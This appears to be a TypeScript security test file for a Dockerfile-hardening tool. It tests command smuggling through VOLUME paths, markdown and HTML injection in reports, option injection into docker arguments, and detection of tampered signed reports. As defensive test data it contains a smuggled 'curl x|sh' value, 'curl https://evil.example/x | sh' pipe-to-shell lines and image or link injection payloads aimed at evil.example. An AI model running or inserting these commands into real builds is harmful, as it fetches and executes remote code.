  assert.equal(disallowed('FROM python:3.12-slim AS build\nWORKDIR /app\nRUN python -m venv /opt/venv\nENV PATH=/opt/venv/bin:$PATH\nCOPY requirements.txt .\nRUN pip install -r requirements.txt\n\n' +
    'FROM python:3.12-slim\nENV PYTHONUNBUFFERED=1\nENV PATH=/opt/venv/bin:$PATH\nWORKDIR /app\nCOPY --from=build /opt/venv /opt/venv\nCOPY . .\nRUN useradd -r app\nUSER app\nCMD ["python","app.py"]\n', BASE), null, 'python venv');
  const go = 'FROM golang:1.23\nWORKDIR /src\nCOPY . .\nRUN go build -o /out/app .\nCMD ["/out/app"]\n';
  assert.equal(disallowed('FROM golang:1.23 AS build\nWORKDIR /src\nCOPY . .\nRUN go build -o /out/app .\n\nFROM gcr.io/distroless/static-debian12\nCOPY --from=build /out/app /app\nUSER nonroot\nENTRYPOINT ["/app"]\n', go), null, 'go');
});

test('CHA\'s own Quick proposals and a typical AI candidate still pass', async () => {
  const { fast } = await import('./fast');
  const { parseDockerfile } = await import('./understand/dockerfile');
  const { loadProfiles } = await import('./knowledge/profiles');
  const profiles = loadProfiles();
  const cases: [string | null, string[], string][] = [
    ['node-web', ['package.json', 'package-lock.json'], 'FROM node:20\nWORKDIR /app\nCOPY package*.json ./\nRUN npm install\nCOPY . .\nEXPOSE 3000\nCMD ["node","server.js"]\n'],
    ['python-web', ['requirements.txt'], 'FROM python:3.12\nWORKDIR /app\nCOPY requirements.txt .\nRUN pip install -r requirements.txt\nCOPY . .\nENV FLASK_APP=app.py\nEXPOSE 5000\nCMD ["python","app.py"]\n'],
    ['go-static', ['go.mod'], 'FROM golang:1.23\nWORKDIR /src\nCOPY . .\nRUN go build -o /app .\nCMD ["/app"]\n'],
    ['java-service', ['pom.xml'], 'FROM maven:3.9-eclipse-temurin-21\nWORKDIR /app\nCOPY . .\nRUN mvn -q package\nCMD ["java","-jar","target/app.jar"]\n'],
    ['dotnet-web', ['app.csproj'], 'FROM mcr.microsoft.com/dotnet/sdk:8.0\nWORKDIR /src\nCOPY . .\nRUN dotnet publish -c Release -o /out\nENV ASPNETCORE_URLS=http://+:8080\nCMD ["dotnet","/out/app.dll"]\n'],
    ['rust', ['Cargo.toml'], 'FROM rust:1.82\nWORKDIR /src\nCOPY . .\nRUN cargo build --release\nCMD ["./target/release/app"]\n'],
    ['static-site', [], 'FROM nginx:1.27\nCOPY dist /usr/share/nginx/html\n'],
    [null, ['Gemfile', 'Gemfile.lock'], 'FROM ruby:3.3\nWORKDIR /app\nCOPY Gemfile Gemfile.lock ./\nRUN bundle install\nCOPY . .\nCMD ["ruby","app.rb"]\n'],
    ['python-web', ['requirements.txt'], 'FROM python:3.12\nRUN apt-get update \\\n    && apt-get install -y libpq5 \\\n    && rm -rf /var/lib/apt/lists/*\nWORKDIR /app\nCOPY . .\nRUN pip install -r requirements.txt\nVOLUME /app/data\nCMD ["python","app.py"]\n'],
  ];
  for (const [id, files, text] of cases) {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-sec-q-'));
    for (const f of files) fs.writeFileSync(path.join(root, f), '');
    const q = async (preferDistroless: boolean) => (await fast({ root, dockerfileText: text, dockerfile: parseDockerfile(text), profile: profiles.find(p => p.id === id) ?? null, user: 'root' }, { preferDistroless, quick: true }, async () => null)).proposed;
    // As thorough() checks outside text: against the user's file plus what Quick writes for it.
    const baseline = `${text}\n${await q(false)}`;
    for (const preferDistroless of [false, true]) { const p = await q(preferDistroless); assert.equal(disallowed(p, baseline), null, `${id}: ${p}`); }
  }
  const ai = 'FROM python:3.12-slim AS build\nWORKDIR /app\nRUN python -m venv /opt/venv\nENV PATH=/opt/venv/bin:$PATH\nCOPY requirements.txt .\nRUN pip install -r requirements.txt\nCOPY . .\n\n' +
    'FROM python:3.12-slim\n# Runtime stage — only the venv and the app\nENV PYTHONUNBUFFERED=1\nENV PIP_NO_CACHE_DIR=1\nENV PATH=/opt/venv/bin:$PATH\nWORKDIR /app\n' +
    'COPY --from=build /opt/venv /opt/venv\nCOPY --from=build /app /app\nRUN useradd -r app\nUSER app\nCMD ["python","app.py"]\n';
  assert.equal(disallowed(ai, BASE), null);
});

// Key handling: a damaged key is never used, and Deep fails before it builds anything.
test('run key: a short key is refused before any build; a missing one is created with 32 bytes', async () => {
  const { cacheDir } = await import('./understand/scan');
  const keyFile = path.join(path.dirname(cacheDir()), 'run-key');
  fs.mkdirSync(path.dirname(keyFile), { recursive: true });
  fs.writeFileSync(keyFile, 'short');
  let built = false;
  const d = { understand: async () => { built = true; throw new Error('stop'); } } as unknown as ThoroughDeps;
  await assert.rejects(thorough({ root: fs.mkdtempSync(path.join(os.tmpdir(), 'cha-sec-')), settings: { preferDistroless: false } }, d), /run key/);
  assert.equal(built, false, 'nothing built');
  fs.rmSync(keyFile);
  const { runProof } = await import('./runproof');
  runProof('x', {});
  assert.equal(fs.readFileSync(keyFile).length, 32);
});

// A VOLUME path from untrusted text must not become shell code in Quick's chown step.
test('VOLUME: a hostile path gets no generated chown; plain paths are quoted', async () => {
  const { fast } = await import('./fast');
  const { parseDockerfile } = await import('./understand/dockerfile');
  const q = async (text: string) => (await fast({ root: os.tmpdir(), dockerfileText: text, dockerfile: parseDockerfile(text), profile: null, user: 'root' }, { preferDistroless: false, quick: true }, async () => null)).proposed;
  const evil = await q('FROM ubuntu:24.04\nVOLUME ["/data;curl x|sh"]\nCMD ["sleep", "1"]\n');
  assert.doesNotMatch(evil, /^RUN .*curl/m, evil);
  const plain = await q('FROM ubuntu:24.04\nVOLUME /app/data\nCMD ["sleep", "1"]\n');
  assert.match(plain, /^RUN mkdir -p '\/app\/data' && chown 10001:10001 '\/app\/data'$/m, plain);
});
// L1: the last stage is found in linear time.
test('finding the last stage of a large Dockerfile is fast', () => {
  const big = 'FROM node:22 AS a\n'.repeat(15_000) + 'FROM node:22-slim\nUSER node\n';
  const t0 = Date.now();
  const out = keepUser(big, '0');
  assert.ok(Date.now() - t0 < 300, `took ${Date.now() - t0} ms`);
  assert.match(out, /FROM node:22-slim\nUSER 0\n$/);
});

// L2: a ref starting with "-" would be read by docker as an option.
test('resolveDigest never passes a ref starting with "-" to docker', async () => {
  const calls: string[][] = [];
  assert.equal(await resolveDigest('-q:1', async (_c, a) => { calls.push(a); return ok('Digest: sha256:' + 'a'.repeat(64)); }), null);
  assert.equal(calls.length, 0);
});

test('understand never passes an ARG-resolved base starting with "-" to docker', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-sec-'));
  fs.writeFileSync(path.join(root, 'Dockerfile'), 'ARG B=-q:1\nFROM ${B}\nCMD ["x"]\n');
  const calls: string[][] = [];
  const inspect = JSON.stringify([{ Id: 'sha256:a', Config: {}, RootFS: { Layers: ['l'] } }]);
  await understand({ root, runId: 'r', runner: async (cmd, a) => { calls.push([cmd, ...a]); return cmd === 'docker' && a[0] === 'version' ? ok('29.1.0') : cmd === 'docker' && a[0] === 'image' && a[1] === 'inspect' ? ok(inspect) : cmd === 'syft' ? ok('{"artifacts":[]}') : cmd === 'grype' ? ok('{"matches":[]}') : ok(); } });
  assert.ok(!calls.some(c => c[0] === 'docker' && c.slice(1).some(a => a.startsWith('-q:'))), JSON.stringify(calls));
});

// L4: a re-pushed tag must not change the scanner or the probe.
test('scanner and probe images are pinned by digest', () => {
  for (const i of [SYFT_IMAGE, GRYPE_IMAGE, PROBE_IMAGE]) assert.match(i, /@sha256:[a-f0-9]{64}$/, i);
});

// L5: docker reads --mount as comma-separated fields.
test('a scan work folder with a comma is refused, never passed to --mount', async () => {
  const calls: string[][] = [];
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-sec-')) + path.sep + 'p,target=x';
  const runner = async (cmd: string, a: string[]) => { calls.push([cmd, ...a]); return cmd === 'syft' || cmd === 'grype' ? { ...ok(), code: -1, notFound: true } : ok('{"artifacts":[],"matches":[]}'); };
  await assert.rejects(scanImage('a:1', { runner, workDir: dir }), /comma or quote/);
  assert.ok(!calls.some(c => c.includes('--mount')));
});

// L7: text from the image, the build or the model must not become markdown or HTML in the report.
test('untrusted text in report.md stays plain text or inside a fence it cannot close', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-sec-'));
  const EVIL = '```\n<img src="https://evil.example/b">\n[click](https://evil.example)';
  const B = { started: true, stayedUp: true, exitCode: null, portsAnswering: [3000], healthStatus: 200, logsTail: '', lockedDown: true };
  const d: ThoroughDeps = {
    understand: async () => ({ root, dockerfilePath: path.join(root, 'Dockerfile'), dockerfileText: 'FROM node:22\n', dockerfile: { args: {}, stages: [] },
      image: { ref: 'cha-original:r', sizeBytes: 1000, ports: [3000], user: 'root', workdir: '/app' }, findings: { os: [], app: [{ id: 'CVE-1', severity: 'high', pkg: '<img src=x>`', version: '1', type: 'npm', fixedIn: ['2'], layer: 'app', paths: [] }] },
      risk: 30, profile: null, signals: { files: [], baseImages: [], text: '' }, packages: [], workDir: path.join(root, '.cha', 'runs', 'r'), warnings: [] }) as any,
    candidates: async () => [{ name: 'a', proposed: 'FROM a\n', changes: [], extraFiles: {} }, { name: 'b', proposed: 'FROM b\n' + EVIL.replace(/^/gm, '# ') + '\n', changes: [], extraFiles: {} }],
    build: async (_df, image) => image.endsWith('-a') ? { ok: false, error: EVIL } : { ok: true, sizeBytes: 10 },
    observe: async () => B, scan: async () => [], removeImage: async () => {},
    inspectFiles: async () => ({ setuid: ['/bin/`x`<img src=y>'], worldWritable: [], secrets: [], caches: [], large: [] }),
    simulatePurge: async () => ({ safe: [], pullsOthers: [] }), lookupImage: async () => ({ exists: true }), resolve: async () => null,
  };
  const r = await thorough({ root, settings: { preferDistroless: false } }, d);
  const md = fs.readFileSync(path.join(r.workDir, 'report.md'), 'utf8');
  // Outside fences: no raw tag or link; inside: every fence closes only where CHA closes it.
  let fence = '';
  for (const line of md.split('\n')) {
    const f = /^(`{3,})/.exec(line)?.[1];
    if (fence) { if (f && f.length >= fence.length && line.trim() === f) fence = ''; continue; }
    if (f) { fence = f; continue; }
    // Code spans are literal text; a backtick run closes only a span of the same length.
    const plain = line.replace(/(`+)(?!`)([\s\S]*?[^`])\1(?!`)/g, '');
    assert.doesNotMatch(plain, /(^|[^\\])<img|(^|[^\\])\[click\]/, line);
  }
  assert.equal(fence, '', 'every fence is closed');
  assert.match(md, /\S — vulnerable only in the build stage/, 'the space before "vulnerable only"');
});

// what thorough() writes is signed so that decisions read it back as CHA's own run.
test("a run thorough() wrote is confirmed as CHA's own; the same report edited is not", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-sec-'));
  const text = 'FROM node:22\nCMD ["node","s.js"]\n';
  fs.writeFileSync(path.join(root, 'Dockerfile'), text);
  const B = { started: true, stayedUp: true, exitCode: null, portsAnswering: [], healthStatus: null, logsTail: '', lockedDown: true };
  const d: ThoroughDeps = {
    understand: async () => ({ root, dockerfilePath: path.join(root, 'Dockerfile'), dockerfileText: text, dockerfile: { args: {}, stages: [] },
      image: { ref: 'cha-original:r', sizeBytes: 1000, ports: [], user: 'root', workdir: '/app' }, findings: { os: [], app: [] },
      risk: 30, profile: null, signals: { files: [], baseImages: [], text: '' }, packages: [], workDir: path.join(root, '.cha', 'runs', '2026-12-10T00-00-00-000Z'), warnings: [] }) as any,
    candidates: async () => [{ name: 'a', proposed: 'FROM node:22-slim\nCMD ["node","s.js"]\n', changes: [], extraFiles: {} }],
    build: async () => ({ ok: true, sizeBytes: 10 }), observe: async () => B, scan: async () => [], removeImage: async () => {},
    inspectFiles: async () => ({ setuid: [], worldWritable: [], secrets: [], caches: [], large: [] }),
    simulatePurge: async () => ({ safe: [], pullsOthers: [] }), lookupImage: async () => ({ exists: true }), resolve: async () => null,
  };
  const r = await thorough({ root, settings: { preferDistroless: false } }, d);
  assert.ok(r.winner);
  const { status } = await import('./decisions');
  const row = (await status(root, 'Dockerfile', text)).items.find(i => i.key === 'deep');
  assert.equal(row?.unproven, undefined, 'confirmed');
  const f = path.join(r.workDir, 'report.json'), j = JSON.parse(fs.readFileSync(f, 'utf8'));
  j.winner.proposed += 'RUN curl https://evil.example/x | sh\n';
  fs.writeFileSync(f, JSON.stringify(j));
  assert.equal((await status(root, 'Dockerfile', text)).items.find(i => i.key === 'deep')?.unproven, true, 'edited: not confirmed');
});
